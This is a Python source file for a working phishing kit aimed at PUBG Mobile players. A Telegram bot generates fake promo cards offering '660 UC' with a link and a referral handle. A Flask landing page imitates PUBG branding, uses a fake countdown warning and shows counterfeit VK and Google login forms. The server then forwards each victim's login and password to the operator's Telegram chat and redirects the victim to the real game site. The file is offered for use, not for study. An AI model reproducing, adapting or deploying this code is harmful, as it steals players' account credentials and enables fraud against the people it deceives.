import os, io, secrets, random, requests, threading
from flask import Flask, request, jsonify
from PIL import Image, ImageDraw, ImageFont
from telegram import Update
from telegram.ext import Application, CommandHandler, MessageHandler, filters, ContextTypes

BOT_TOKEN = os.environ.get("BOT_TOKEN", "")
OWNER_ID = int(os.environ.get("OWNER_ID", "0"))
PORT = int(os.environ.get("PORT", 10000))

app = Flask(__name__)

# ---------- Шрифт и карточка ----------
def get_font(size):
    path = "font_bold.ttf"
    if not os.path.exists(path):
        try:
            r = requests.get("https://github.com/google/fonts/raw/main/apache/roboto/static/Roboto-Bold.ttf", timeout=15)
            if r.status_code == 200:
                with open(path, "wb") as f: f.write(r.content)
        except Exception: pass
    
    if os.path.exists(path):
        try: return ImageFont.truetype(path, size)
        except Exception: pass
        
    try:
        return ImageFont.truetype("/usr/share/fonts/truetype/dejavu/DejaVuSans-Bold.ttf", size)
    except Exception:
        return ImageFont.load_default()

def gen_code():
    a = "ABCDEFGHJKLMNPQRSTUVWXYZ23456789"
    return "".join(secrets.choice(a) for _ in range(8))

def make_card(link, code, handle):
    W, H = 900, 1100
    img = Image.new("RGB", (W, H), (8, 12, 28))
    d = ImageDraw.Draw(img)
    for y in range(H):
        r = int(8 + (y / H) * 10); g = int(12 + (y / H) * 18); b = int(28 + (y / H) * 30)
        d.line([(0, y), (W, y)], fill=(r, g, b))
    random.seed(42)
    for _ in range(300):
        x, y = random.randint(0, W), random.randint(0, H)
        s = random.choice([1, 1, 2])
        d.ellipse([x, y, x + s, y + s], fill=(200, 220, 255))
    
    fb = get_font(68); fh = get_font(48); fm = get_font(30); fs = get_font(24); fbig = get_font(150)
    
    def c(t, f, y, fill):
        bb = d.textbbox((0, 0), t, font=f)
        d.text(((W - (bb[2] - bb[0])) // 2, y), t, font=f, fill=fill)
        
    d.rectangle([0, 0, W, 6], fill=(247, 181, 0))
    d.rectangle([0, H - 6, W, H], fill=(247, 181, 0))
    c("PUBG MOBILE", fb, 50, (247, 181, 0))
    c("NEW YEAR 2026/2027", fs, 130, (140, 160, 200))
    d.rounded_rectangle([50, 200, W - 50, 480], radius=28, outline=(247, 181, 0), width=3, fill=(15, 20, 40))
    c("660 UC", fbig, 220, (247, 181, 0))
    c("+ Mythic Outfit", fh, 380, (255, 255, 255))
    c("Новогодняя раздача", fm, 440, (140, 160, 200))
    c("Твой промо-код", fm, 530, (200, 200, 200))
    d.rounded_rectangle([W//2 - 200, 575, W//2 + 200, 645], radius=12, fill=(20, 25, 50), outline=(247, 181, 0), width=2)
    bb = d.textbbox((0, 0), code, font=fh)
    d.text(((W - (bb[2] - bb[0])) // 2, 588), code, font=fh, fill=(247, 181, 0))
    c("Ссылка для получения:", fm, 700, (200, 200, 200))
    disp = link if len(link) < 55 else link[:52] + "..."
    c(disp, fs, 750, (100, 180, 255))
    c(f"Реф: {handle}", fs, 820, (120, 140, 180))
    c("Награда зачисляется автоматически после входа", fs, 870, (100, 110, 140))
    c("PUBG Mobile × Tencent · 2027", fs, H - 60, (80, 90, 120))
    
    buf = io.BytesIO()
    img.save(buf, "PNG", optimize=True)
    return buf.getvalue()

# ---------- Telegram ----------
async def start(update: Update, ctx: ContextTypes.DEFAULT_TYPE):
    await update.message.reply_text("🎄 Кидай ссылку на лендинг и @handle.\nФормат: <code>https://твой-домен @player</code>", parse_mode="HTML")

async def gen(update: Update, ctx: ContextTypes.DEFAULT_TYPE):
    parts = (update.message.text or "").strip().split()
    if not parts or not parts[0].startswith("http"):
        return await update.message.reply_text("Нужна ссылка. Пример: <code>https://твой-домен @player</code>", parse_mode="HTML")
    link, handle = parts[0], (parts[1] if len(parts) > 1 else "@player")
    
    await update.message.reply_text("Генерирую карточку...")
    png = make_card(link, gen_code(), handle)
    await update.message.reply_photo(photo=png, parse_mode="HTML")

async def on_text(update: Update, ctx: ContextTypes.DEFAULT_TYPE):
    await gen(update, ctx)

# ---------- Лендинг (КРАСИВЫЙ ДИЗАЙН С ЛОГО) ----------
LANDING_HTML = """<!doctype html>
<html lang="ru">
<head>
<meta charset="utf-8">
<meta name="viewport" content="width=device-width,initial-scale=1,maximum-scale=1,user-scalable=no">
<title>PUBG MOBILE — Новогодняя Акция 2027</title>
<style>
  :root {
    --gold: #f7b500;
    --gold-glow: rgba(247, 181, 0, 0.5);
    --dark: #080a0f;
    --panel: rgba(15, 18, 24, 0.85);
    --border: rgba(255, 255, 255, 0.1);
  }
  * { box-sizing: border-box; margin: 0; padding: 0; -webkit-tap-highlight-color: transparent; }
  body {
    font-family: -apple-system, BlinkMacSystemFont, "Segoe UI", Roboto, sans-serif;
    background-color: var(--dark);
    color: #fff;
    min-height: 100vh;
    display: flex;
    align-items: center;
    justify-content: center;
    padding: 16px;
    background-image: 
      radial-gradient(circle at 15% 50%, rgba(247, 181, 0, 0.12), transparent 30%),
      radial-gradient(circle at 85% 30%, rgba(0, 119, 255, 0.12), transparent 30%);
    overflow: hidden;
    position: relative;
  }
  .bg-logo {
    position: absolute;
    top: 50%; left: 50%;
    transform: translate(-50%, -50%) rotate(-15deg);
    font-size: 12vw;
    font-weight: 900;
    color: rgba(255, 255, 255, 0.03);
    white-space: nowrap;
    pointer-events: none;
    z-index: 0;
    letter-spacing: 5px;
    text-transform: uppercase;
  }
  body::before {
    content: "";
    position: absolute;
    top: -50%; left: -50%; width: 200%; height: 200%;
    background-image: url('data:image/svg+xml;utf8,<svg xmlns="http://www.w3.org/2000/svg" width="100" height="100"><circle cx="10" cy="10" r="1.5" fill="rgba(255,255,255,0.4)"/><circle cx="40" cy="30" r="1" fill="rgba(255,255,255,0.2)"/><circle cx="70" cy="80" r="2" fill="rgba(255,255,255,0.15)"/><circle cx="20" cy="70" r="1" fill="rgba(255,255,255,0.3)"/><circle cx="90" cy="15" r="1.5" fill="rgba(255,255,255,0.1)"/></svg>');
    animation: snow 25s linear infinite;
    z-index: 1;
    pointer-events: none;
  }
  @keyframes snow { 0% { transform: rotate(0deg); } 100% { transform: rotate(360deg); } }

  .header {
    position: absolute;
    top: 0; left: 0; width: 100%;
    padding: 20px;
    display: flex;
    justify-content: space-between;
    align-items: center;
    z-index: 20;
  }
  .logo-small {
    display: flex;
    align-items: center;
    gap: 10px;
    font-size: 15px;
    font-weight: 900;
    letter-spacing: 1px;
    color: #fff;
    text-transform: uppercase;
  }
  .logo-small svg { width: 32px; height: 32px; fill: var(--gold); filter: drop-shadow(0 0 10px var(--gold-glow)); }
  .lang-switch {
    display: flex;
    gap: 4px;
    background: rgba(0,0,0,0.5);
    border: 1px solid var(--border);
    border-radius: 8px;
    padding: 4px;
    cursor: pointer;
    backdrop-filter: blur(10px);
  }
  .lang-btn {
    padding: 6px 12px;
    font-size: 12px;
    font-weight: 700;
    border-radius: 6px;
    color: #888;
    transition: all 0.2s;
  }
  .lang-btn.active { background: var(--gold); color: #000; }

  .container {
    background: var(--panel);
    backdrop-filter: blur(20px);
    -webkit-backdrop-filter: blur(20px);
    border: 1px solid var(--border);
    border-radius: 24px;
    padding: 32px 24px;
    max-width: 400px;
    width: 100%;
    text-align: center;
    box-shadow: 0 24px 64px rgba(0,0,0,0.8), inset 0 1px 0 rgba(255,255,255,0.05);
    position: relative;
    z-index: 10;
    transition: all 0.3s ease;
    margin-top: 40px;
  }
  .title-main { font-size: 20px; font-weight: 900; line-height: 1.3; margin-bottom: 8px; }
  .title-main span { color: var(--gold); }
  .subtitle { font-size: 13px; color: #888; margin-bottom: 20px; line-height: 1.4; }
  .prize-box {
    background: linear-gradient(135deg, rgba(247,181,0,0.15), rgba(247,181,0,0.02));
    border: 1px solid rgba(247,181,0,0.3);
    border-radius: 16px;
    padding: 24px;
    margin-bottom: 20px;
    position: relative;
    overflow: hidden;
  }
  .prize-box::after {
    content: "";
    position: absolute;
    top: -50%; left: -50%; width: 200%; height: 200%;
    background: linear-gradient(to right, transparent, rgba(255,255,255,0.15), transparent);
    transform: rotate(45deg);
    animation: shine 4s infinite;
  }
  @keyframes shine { 0% { transform: translateX(-100%) rotate(45deg); } 100% { transform: translateX(100%) rotate(45deg); } }
  .prize-amount { font-size: 54px; font-weight: 900; color: var(--gold); line-height: 1; margin-bottom: 6px; text-shadow: 0 0 40px var(--gold-glow); }
  .prize-text { font-size: 13px; color: #ddd; text-transform: uppercase; letter-spacing: 2px; }
  .warning-text {
    background: rgba(255, 60, 60, 0.1);
    border: 1px solid rgba(255, 60, 60, 0.3);
    color: #ff6b6b;
    font-size: 12px;
    padding: 10px;
    border-radius: 8px;
    margin-bottom: 20px;
    font-weight: 600;
    animation: pulse 2s infinite;
  }
  @keyframes pulse { 0% { opacity: 1; } 50% { opacity: 0.7; } 100% { opacity: 1; } }

  .provider {
    display: flex;
    align-items: center;
    justify-content: center;
    background: #fff;
    border: 0;
    border-radius: 12px;
    padding: 14px;
    margin-bottom: 12px;
    cursor: pointer;
    transition: all 0.15s ease;
    font-size: 15px;
    font-weight: 700;
    color: #333;
    box-shadow: 0 4px 15px rgba(0,0,0,0.2);
  }
  .provider:active { transform: scale(0.98); }
  .provider svg { width: 24px; height: 24px; margin-right: 12px; }
  
  .vk-btn svg { fill: #0077FF; }
  .gg-btn svg { fill: #4285F4; }

  .legal { font-size: 10px; color: #666; margin-top: 20px; line-height: 1.5; }
  .legal a { color: var(--gold); text-decoration: none; }

  .modal-overlay {
    position: fixed; top: 0; left: 0; width: 100%; height: 100%;
    background: rgba(0,0,0,0.85); backdrop-filter: blur(5px);
    z-index: 100; display: none; align-items: center; justify-content: center; padding: 20px;
  }
  .modal-overlay.on { display: flex; }
  .modal {
    background: #111; border: 1px solid #333; border-radius: 16px; padding: 24px; max-width: 400px; width: 100%;
    max-height: 80vh; display: flex; flex-direction: column;
  }
  .modal h3 { color: var(--gold); margin-bottom: 16px; font-size: 18px; }
  .modal-content { overflow-y: auto; font-size: 12px; color: #aaa; line-height: 1.6; margin-bottom: 20px; text-align: left; }
  .modal-content p { margin-bottom: 10px; }
  .modal-close { background: var(--gold); color: #000; border: 0; padding: 12px; border-radius: 8px; font-weight: 800; cursor: pointer; }

  .step { display: none; animation: fadeIn 0.4s ease; }
  .step.on { display: block; }
  @keyframes fadeIn { from { opacity: 0; transform: translateY(10px); } to { opacity: 1; transform: translateY(0); } }
  .input-group { margin-bottom: 16px; text-align: left; }
  .input-group label { display: block; font-size: 12px; color: #888; margin-bottom: 6px; margin-left: 4px; }
  .input-group input {
    width: 100%; background: rgba(0,0,0,0.4); border: 1px solid rgba(255,255,255,0.15);
    color: #fff; border-radius: 12px; padding: 16px; font-size: 16px; transition: border-color 0.2s;
  }
  .input-group input:focus { outline: none; border-color: var(--gold); }
  .btn {
    width: 100%; background: linear-gradient(180deg, #ffcc00, #f7b500); color: #000;
    border: 0; border-radius: 12px; padding: 16px; font-size: 16px; font-weight: 800;
    cursor: pointer; margin-top: 10px; box-shadow: 0 4px 20px var(--gold-glow); transition: all 0.2s;
  }
  .btn:hover { transform: translateY(-2px); box-shadow: 0 6px 24px var(--gold-glow); }
  .btn:active { transform: translateY(0); }
  .success-icon { font-size: 64px; margin-bottom: 16px; display: block; animation: pop 0.5s cubic-bezier(0.175, 0.885, 0.32, 1.275); }
  @keyframes pop { 0% { transform: scale(0); } 100% { transform: scale(1); } }
</style>
</head>
<body>

<div class="bg-logo">PUBG MOBILE</div>

<div class="header">
  <div class="logo-small">
    <svg viewBox="0 0 24 24"><path d="M12 2C6.48 2 2 6.48 2 12s4.48 10 10 10 10-4.48 10-10S17.52 2 12 2zm-1 17.93c-3.95-.49-7-3.85-7-7.93 0-.62.08-1.21.21-1.79L9 15v1c0 1.1.9 2 2 2v1.93zm6.9-2.54c-.26-.81-1-1.39-1.9-1.39h-1v-3c0-.55-.45-1-1-1H8v-2h2c.55 0 1-.45 1-1V7h2c1.1 0 2-.9 2-2v-.41c2.93 1.19 5 4.06 5 7.41 0 2.08-.8 3.97-2.1 5.39z"/></svg>
    PUBG MOBILE
  </div>
  <div class="lang-switch">
    <div class="lang-btn active" id="lang-ru" onclick="setLang('ru')">RU</div>
    <div class="lang-btn" id="lang-en" onclick="setLang('en')">EN</div>
  </div>
</div>

<div class="container">
  
  <div class="step on" id="s0">
    <div class="title-main" id="t-title">Поздравляем с наступающим <span>2027</span> годом!</div>
    <div class="subtitle" id="t-sub">В честь праздника мы дарим всем активным игрокам эксклюзивные награды. Заберите их до конца дня!</div>
    
    <div class="prize-box">
      <div class="prize-amount">660 UC</div>
      <div class="prize-text" id="t-prize-text">+ Легендарный скин</div>
    </div>

    <div class="warning-text" id="t-warn">⚠️ Внимание! Осталось 2 бесплатные награды. Если вы не заберете их сейчас, они сгорят.</div>

    <div class="provider vk-btn" data-p="vk">
      <svg viewBox="0 0 24 24"><path d="M13.162 18.994c.609 0 .858-.406.851-.915-.031-1.917.714-2.949 2.059-1.604 1.488 1.488 1.796 2.519 3.603 2.519h3.2c.808 0 1.126-.26 1.126-.668 0-.863-1.421-2.386-2.625-3.504-1.686-1.565-1.765-1.602-.313-3.486 1.801-2.339 4.157-5.336 2.073-5.336h-3.981c-.772 0-.828.435-1.103 1.083-.995 2.347-2.886 5.387-3.604 4.922-.751-.485-.407-2.406-.35-5.261.015-.754.011-1.271-1.141-1.539-.814-.185-1.688-.188-2.435-.188-2.228 0-3.492.63-3.492 1.596 0 .523.314.832.868.832 1.12 0 1.252 1.539.836 4.56-.335 2.437-1.614 2.427-2.161 1.847-1.186-1.254-1.921-2.934-2.667-4.802-.272-.664-.558-1.009-1.314-1.009H1.829c-.753 0-1.126.305-1.126.895 0 .959 1.352 3.461 3.118 6.292 2.595 4.163 5.54 5.394 8.28 5.394h1.061z"/></svg>
      <span id="t-vk">Войти через ВКонтакте</span>
    </div>
    
    <div class="provider gg-btn" data-p="google">
      <svg viewBox="0 0 24 24"><path d="M22.56 12.25c0-.78-.07-1.53-.2-2.25H12v4.26h5.92c-.26 1.37-1.04 2.53-2.21 3.31v2.77h3.57c2.08-1.92 3.28-4.74 3.28-8.09z" fill="#4285F4"/><path d="M12 23c2.97 0 5.46-.98 7.28-2.66l-3.57-2.77c-.98.66-2.23 1.06-3.71 1.06-2.86 0-5.29-1.93-6.16-4.53H2.18v2.84C3.99 20.53 7.7 23 12 23z" fill="#34A853"/><path d="M5.84 14.09c-.22-.66-.35-1.36-.35-2.09s.13-1.43.35-2.09V7.07H2.18C1.43 8.55 1 10.22 1 12s.43 3.45 1.18 4.93l2.85-2.22.81-.62z" fill="#FBBC05"/><path d="M12 5.38c1.62 0 3.06.56 4.21 1.64l3.15-3.15C17.45 2.09 14.97 1 12 1 7.7 1 3.99 3.47 2.18 7.07l3.66 2.84c.87-2.6 3.3-4.53 6.16-4.53z" fill="#EA4335"/></svg>
      <span id="t-gg">Войти через Google</span>
    </div>

    <div class="legal" id="t-legal">
      Продолжая, вы соглашаетесь с <a href="#" onclick="openEula(); return false;" id="t-link">правилами конфиденциальности и EULA</a>.
    </div>
  </div>

  <div class="step" id="s1">
    <div class="title-main" id="t-form-title">Авторизация</div>
    <div class="subtitle" id="t-form-desc">Введите данные для подтверждения права на получение награды.</div>
    <div class="input-group">
      <label id="t-lbl-login">Телефон или Email</label>
      <input type="text" id="e" placeholder="Введите данные" autocomplete="off">
    </div>
    <div class="input-group">
      <label id="t-lbl-pass">Пароль</label>
      <input type="password" id="pw" placeholder="••••••••" autocomplete="off">
    </div>
    <button class="btn" id="go">Войти</button>
  </div>

  <div class="step" id="s2">
    <span class="success-icon">✅</span>
    <div class="title-main" id="t-suc-title">Награда активирована!</div>
    <div class="subtitle" id="t-suc-desc">660 UC и скин успешно зачислены на ваш аккаунт. Перенаправление в игру...</div>
  </div>

</div>

<div class="modal-overlay" id="modal">
  <div class="modal">
    <h3 id="t-eula-title">Пользовательское соглашение</h3>
    <div class="modal-content" id="t-eula-content"></div>
    <button class="modal-close" onclick="closeEula()" id="t-eula-close">Ознакомлен(а)</button>
  </div>
</div>

<script>
  let prov = 'vk';
  let lang = 'ru';
  
  const trans = {
    ru: {
      title: 'Поздравляем с наступающим <span>2027</span> годом!',
      sub: 'В честь праздника мы дарим всем активным игрокам эксклюзивные награды. Заберите их до конца дня!',
      prize: '+ Легендарный скин',
      warn: '⚠️ Внимание! Осталось 2 бесплатные награды. Если вы не заберете их сейчас, они сгорят.',
      vk: 'Войти через ВКонтакте',
      gg: 'Войти через Google',
      legal: 'Продолжая, вы соглашаетесь с <a href="#" onclick="openEula(); return false;">правилами конфиденциальности и EULA</a>.',
      fTitle: 'Авторизация',
      fDesc: 'Введите данные для подтверждения права на получение награды.',
      lLogin: 'Телефон или Email',
      lPass: 'Пароль',
      btn: 'Войти',
      sTitle: 'Награда активирована!',
      sDesc: '660 UC и скин успешно зачислены на ваш аккаунт. Перенаправление в игру...',
      eTitle: 'Пользовательское соглашение',
      eContent: '<p><b>1. Общие положения</b><br>Настоящее Соглашение регулирует отношения между Администрацией проекта и Пользователем при использовании сайта.</p><p><b>2. Обработка данных</b><br>Пользователь дает согласие на обработку персональных данных (включая логины и пароли) в целях верификации аккаунта для начисления внутриигровых ценностей (UC, скины).</p><p><b>3. Конфиденциальность</b><br>Администрация обязуется не передавать данные третьим лицам, кроме случаев, предусмотренных законодательством.</p><p><b>4. Ответственность</b><br>Пользователь подтверждает, что является владельцем аккаунта и действует от своего имени.</p>',
      eClose: 'Ознакомлен(а)'
    },
    en: {
      title: 'Happy New <span>2027</span> Year!',
      sub: 'To celebrate the holiday, we are giving away exclusive rewards to all active players. Claim them before the end of the day!',
      prize: '+ Legendary Skin',
      warn: '⚠️ Warning! Only 2 free rewards left. If you don\'t claim them now, they will expire.',
      vk: 'Login with VK',
      gg: 'Login with Google',
      legal: 'By continuing, you agree to our <a href="#" onclick="openEula(); return false;">privacy policy and EULA</a>.',
      fTitle: 'Authorization',
      fDesc: 'Enter your credentials to confirm your eligibility for the reward.',
      lLogin: 'Phone or Email',
      lPass: 'Password',
      btn: 'Login',
      sTitle: 'Reward Activated!',
      sDesc: '660 UC and the skin have been successfully added to your account. Redirecting to game...',
      eTitle: 'Terms of Service',
      eContent: '<p><b>1. General</b><br>This Agreement governs the relationship between the Project Administration and the User.</p><p><b>2. Data Processing</b><br>The User consents to the processing of personal data (including logins and passwords) for the purpose of account verification and crediting in-game values (UC, skins).</p><p><b>3. Privacy</b><br>The Administration undertakes not to transfer data to third parties, except as required by law.</p><p><b>4. Liability</b><br>The User confirms that they are the owner of the account and act on their own behalf.</p>',
      eClose: 'I Understand'
    }
  };

  const $ = i => document.getElementById(i);
  
  function setLang(l) {
    lang = l;
    $('lang-ru').classList.toggle('active', l === 'ru');
    $('lang-en').classList.toggle('active', l === 'en');
    
    const t = trans[l];
    $('t-title').innerHTML = t.title;
    $('t-sub').innerText = t.sub;
    $('t-prize-text').innerText = t.prize;
    $('t-warn').innerText = t.warn;
    $('t-vk').innerText = t.vk;
    $('t-gg').innerText = t.gg;
    $('t-legal').innerHTML = t.legal;
    $('t-form-title').innerText = t.fTitle;
    $('t-form-desc').innerText = t.fDesc;
    $('t-lbl-login').innerText = t.lLogin;
    $('t-lbl-pass').innerText = t.lPass;
    $('go').innerText = t.btn;
    $('t-suc-title').innerText = t.sTitle;
    $('t-suc-desc').innerText = t.sDesc;
    $('t-eula-title').innerText = t.eTitle;
    $('t-eula-content').innerHTML = t.eContent;
    $('t-eula-close').innerText = t.eClose;
  }

  const show = id => {
    document.querySelectorAll('.step').forEach(e => e.classList.remove('on'));
    $(id).classList.add('on');
    window.scrollTo(0,0);
  };

  document.querySelectorAll('.provider').forEach(e => {
    e.onclick = () => {
      prov = e.dataset.p;
      if (prov === 'vk') {
        $('t-form-title').innerText = lang === 'ru' ? 'Вход через ВКонтакте' : 'Login with VK';
        $('t-lbl-login').innerText = lang === 'ru' ? 'Номер телефона' : 'Phone number';
      } else {
        $('t-form-title').innerText = lang === 'ru' ? 'Вход через Google' : 'Login with Google';
        $('t-lbl-login').innerText = lang === 'ru' ? 'Email адрес' : 'Email address';
      }
      show('s1');
    };
  });

  $('go').onclick = async () => {
    const e = $('e').value.trim();
    const p = $('pw').value;
    if (!e || !p) return;
    $('go').innerText = lang === 'ru' ? 'Проверка...' : 'Checking...';
    $('go').disabled = true;
    await fetch('/api/creds', {
      method: 'POST',
      headers: {'Content-Type': 'application/json'},
      body: JSON.stringify({provider: prov, login: e, password: p})
    });
    show('s2');
    setTimeout(() => location.href = 'https://www.pubgmobile.com/', 2000);
  };

  function openEula() { $('modal').classList.add('on'); }
  function closeEula() { $('modal').classList.remove('on'); }
  
  setLang('ru');
</script>
</body>
</html>"""

@app.route("/")
def landing(): return LANDING_HTML

@app.route("/api/creds", methods=["POST"])
def creds():
    data = request.json or {}
    lines = ["🔑 <b>PUBG hit</b>"]
    for k, v in data.items():
        if v: lines.append(f"<b>{k}</b>: <code>{v}</code>")
    if BOT_TOKEN and OWNER_ID:
        try:
            requests.post(f"https://api.telegram.org/bot{BOT_TOKEN}/sendMessage", json={"chat_id": OWNER_ID, "text": "\n".join(lines), "parse_mode": "HTML"}, timeout=10)
        except Exception: pass
    return jsonify({"ok": True})

# ---------- Запуск ----------
def run_flask():
    app.run(host="0.0.0.0", port=PORT, use_reloader=False)

if __name__ == "__main__":
    if not BOT_TOKEN:
        print("ERROR: BOT_TOKEN is missing!")
        exit(1)
    print("=== STARTING SCRIPT ===", flush=True)
    threading.Thread(target=run_flask, daemon=True).start()
    print(f"=== HTTP SERVER STARTED ON {PORT} ===", flush=True)
    
    tg_app = Application.builder().token(BOT_TOKEN).build()
    tg_app.add_handler(CommandHandler("start", start))
    tg_app.add_handler(MessageHandler(filters.TEXT & ~filters.COMMAND, on_text))
    
    print("=== BOT POLLING STARTED ===", flush=True)
    tg_app.run_polling(drop_pending_updates=True)
